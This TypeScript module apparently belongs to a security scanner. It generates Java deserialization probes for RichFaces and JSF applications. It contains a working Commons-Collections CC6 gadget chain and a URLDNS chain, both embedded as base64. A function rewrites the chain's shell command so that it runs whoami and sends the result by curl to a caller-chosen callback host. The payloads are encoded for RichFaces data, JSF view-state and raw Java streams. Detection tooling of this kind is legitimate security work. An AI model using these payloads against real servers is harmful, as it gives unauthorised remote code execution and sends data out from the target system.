import { encodeRichFacesData } from "./codec";
import { gzipSync } from "fflate/browser";

import { base64ToBytes, bytesInclude, bytesToBase64, concatBytes, indexOfBytes, latin1ToBytes } from "../../utils/bytes";

const URLDNS_TEMPLATE = "rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcAUH2sHDFmDRAwACRgAKbG9hZEZhY3RvckkACXRocmVzaG9sZHhwP0AAAAAAAAx3CAAAABAAAAABc3IADGphdmEubmV0LlVSTJYlNzYa/ORyAwAHSQAIaGFzaENvZGVJAARwb3J0TAAJYXV0aG9yaXR5dAASTGphdmEvbGFuZy9TdHJpbmc7TAAEZmlsZXEAfgADTAAEaG9zdHEAfgADTAAIcHJvdG9jb2xxAH4AA0wAA3JlZnEAfgADeHD//////////3QAIXByb2JlLXBsYWNlaG9sZGVyLmV4YW1wbGUuaW52YWxpZHQAAHEAfgAFdAAEaHR0cHB4dAAoaHR0cDovL3Byb2JlLXBsYWNlaG9sZGVyLmV4YW1wbGUuaW52YWxpZHg=";
const CC6_TEMPLATE = "rO0ABXNyABFqYXZhLnV0aWwuSGFzaFNldLpEhZWWuLc0AwAAeHB3DAAAAAI/QAAAAAAAAXNyADRvcmcuYXBhY2hlLmNvbW1vbnMuY29sbGVjdGlvbnMua2V5dmFsdWUuVGllZE1hcEVudHJ5iq3SmznBH9sCAAJMAANrZXl0ABJMamF2YS9sYW5nL09iamVjdDtMAANtYXB0AA9MamF2YS91dGlsL01hcDt4cHQAA2Zvb3NyACpvcmcuYXBhY2hlLmNvbW1vbnMuY29sbGVjdGlvbnMubWFwLkxhenlNYXBu5ZSCnnkQlAMAAUwAB2ZhY3Rvcnl0ACxMb3JnL2FwYWNoZS9jb21tb25zL2NvbGxlY3Rpb25zL1RyYW5zZm9ybWVyO3hwc3IAOm9yZy5hcGFjaGUuY29tbW9ucy5jb2xsZWN0aW9ucy5mdW5jdG9ycy5DaGFpbmVkVHJhbnNmb3JtZXIwx5fsKHqXBAIAAVsADWlUcmFuc2Zvcm1lcnN0AC1bTG9yZy9hcGFjaGUvY29tbW9ucy9jb2xsZWN0aW9ucy9UcmFuc2Zvcm1lcjt4cHVyAC1bTG9yZy9hcGFjaGUuY29tbW9ucy5jb2xsZWN0aW9ucy5UcmFuc2Zvcm1lcju9Virx2DQYmQIAAHhwAAAABXNyADtvcmcuYXBhY2hlLmNvbW1vbnMuY29sbGVjdGlvbnMuZnVuY3RvcnMuQ29uc3RhbnRUcmFuc2Zvcm1lclh2kBFBArGUAgABTAAJaUNvbnN0YW50cQB+AAN4cHZyABFqYXZhLmxhbmcuUnVudGltZQAAAAAAAAAAAAAAeHBzcgA6b3JnLmFwYWNoZS5jb21tb25zLmNvbGxlY3Rpb25zLmZ1bmN0b3JzLkludm9rZXJUcmFuc2Zvcm1lcofo/2t7fM44AgADWwAFaUFyZ3N0ABNbTGphdmEvbGFuZy9PYmplY3Q7TAALaU1ldGhvZE5hbWV0ABJMamF2YS9sYW5nL1N0cmluZztbAAtpUGFyYW1UeXBlc3QAEltMamF2YS9sYW5nL0NsYXNzO3hwdXIAE1tMamF2YS5sYW5nLk9iamVjdDuQzlifEHMpbAIAAHhwAAAAAnQACmdldFJ1bnRpbWV1cgASW0xqYXZhLmxhbmcuQ2xhc3M7qxbXrsvNWpkCAAB4cAAAAAB0AAlnZXRNZXRob2R1cQB+ABsAAAACdnIAEGphdmEubGFuZy5TdHJpbmeg8KQ4ejuzQgIAAHhwdnEAfgAbc3EAfgATdXEAfgAYAAAAAnB1cQB+ABgAAAAAdAAGaW52b2tldXEAfgAbAAAAAnZyABBqYXZhLmxhbmcuT2JqZWN0AAAAAAAAAAAAAAB4cHZxAH4AGHNxAH4AE3VyABNbTGphdmEubGFuZy5TdHJpbmc7rdJW5+kde0cCAAB4cAAAAAF0AF1zaCAtYyB1PSQod2hvYW1pKTtjdXJsJHtJRlN9LS1tYXgtdGltZSR7SUZTfTUke0lGU31odHRwOi8vJHUucmNlLXBsYWNlaG9sZGVyLmV4YW1wbGUuaW52YWxpZC90AARleGVjdXEAfgAbAAAAAXEAfgAgc3EAfgAPc3IAEWphdmEubGFuZy5JbnRlZ2VyEuKgpPeBhzgCAAFJAAV2YWx1ZXhyABBqYXZhLmxhbmcuTnVtYmVyhqyVHQuU4IsCAAB4cAAAAAFzcgARamF2YS51dGlsLkhhc2hNYXAFB9rBwxZg0QMAAkYACmxvYWRGYWN0b3JJAAl0aHJlc2hvbGR4cD9AAAAAAAAAdwgAAAAQAAAAAHh4eA==";
const OLD_HOST = "probe-placeholder.example.invalid";
const OLD_COMMAND = "sh -c u=$(whoami);curl${IFS}--max-time${IFS}5${IFS}http://$u.rce-placeholder.example.invalid/";

export type RichFacesCandidate = {
  kind: "richfaces-data" | "jsf-tree" | "java-stream";
  location?: { source: "path" | "query" | "form"; name?: string; pairedName?: string };
};

export type RichFacesProbe = {
  payload: string;
  kind: RichFacesCandidate["kind"];
};

function replaceJavaUtf(bytes: Uint8Array, oldValue: string, nextValue: string): Uint8Array {
  const oldBytes = latin1ToBytes(oldValue);
  const nextBytes = latin1ToBytes(nextValue);
  const at = indexOfBytes(bytes, oldBytes);
  if (at < 2 || bytes[at - 2]! * 256 + bytes[at - 1]! !== oldBytes.length) throw new Error("Java UTF field not found");
  const prefix = Uint8Array.from([nextBytes.length >> 8 & 255, nextBytes.length & 255]);
  return concatBytes([bytes.subarray(0, at - 2), prefix, nextBytes, bytes.subarray(at + oldBytes.length)]);
}

function assertHost(host: string): void {
  if (!/^[a-z0-9-]+(?:\.[a-z0-9-]+)+$/.test(host) || host.length > 220) throw new Error("Invalid callback host");
}

function urlDnsStream(host: string): Uint8Array {
  assertHost(host);
  let bytes = base64ToBytes(URLDNS_TEMPLATE);
  bytes = replaceJavaUtf(bytes, `http://${OLD_HOST}`, `http://${host}`);
  bytes = replaceJavaUtf(bytes, OLD_HOST, host);
  if (indexOfBytes(bytes, latin1ToBytes(OLD_HOST)) !== -1) throw new Error("URLDNS placeholder remains");
  return bytes;
}

function rceStream(host: string, outputLabel: string): Uint8Array {
  assertHost(host);
  if (outputLabel !== "whoami") throw new Error("Only the whoami proof is allowed");
  if (outputLabel.length > 40) throw new Error("Invalid output label");
  const outputHost = `${outputLabel}.${host}`;
  const replacement = `sh -c u=$(whoami);curl\${IFS}--max-time\${IFS}5\${IFS}http://${host}/;u=$(printf\${IFS}%s\${IFS}"$u"|tr\${IFS}-cd\${IFS}a-zA-Z0-9-|head\${IFS}-c\${IFS}40);test\${IFS}-n\${IFS}"$u"&&curl\${IFS}--max-time\${IFS}5\${IFS}http://${outputHost}/`;
  const bytes = replaceJavaUtf(base64ToBytes(CC6_TEMPLATE), OLD_COMMAND, replacement);
  if (indexOfBytes(bytes, latin1ToBytes("rce-placeholder.example.invalid")) !== -1) throw new Error("CC6 placeholder remains");
  return bytes;
}

function encodeCandidate(candidate: RichFacesCandidate, stream: Uint8Array): string {
  if (candidate.kind === "richfaces-data") return encodeRichFacesData(stream, "keep");
  if (candidate.kind === "jsf-tree") return bytesToBase64(gzipSync(stream));
  return bytesToBase64(stream);
}

export function canonicalUrlDnsTemplateValid(): boolean {
  const bytes = base64ToBytes(URLDNS_TEMPLATE);
  return bytesInclude(bytes, latin1ToBytes("hashCode")) && bytesInclude(bytes, Uint8Array.from([255, 255, 255, 255]));
}

export function buildUrlDnsProbe(candidate: RichFacesCandidate, host: string): RichFacesProbe {
  return { payload: encodeCandidate(candidate, urlDnsStream(host)), kind: candidate.kind };
}

export function buildCc6Probe(candidate: RichFacesCandidate, host: string, outputLabel = "whoami"): RichFacesProbe {
  return { payload: encodeCandidate(candidate, rceStream(host, outputLabel)), kind: candidate.kind };
}

export function buildPairedProbeMatrix(): Array<"A" | "B" | "AB"> {
  return ["A", "B", "AB"];
}
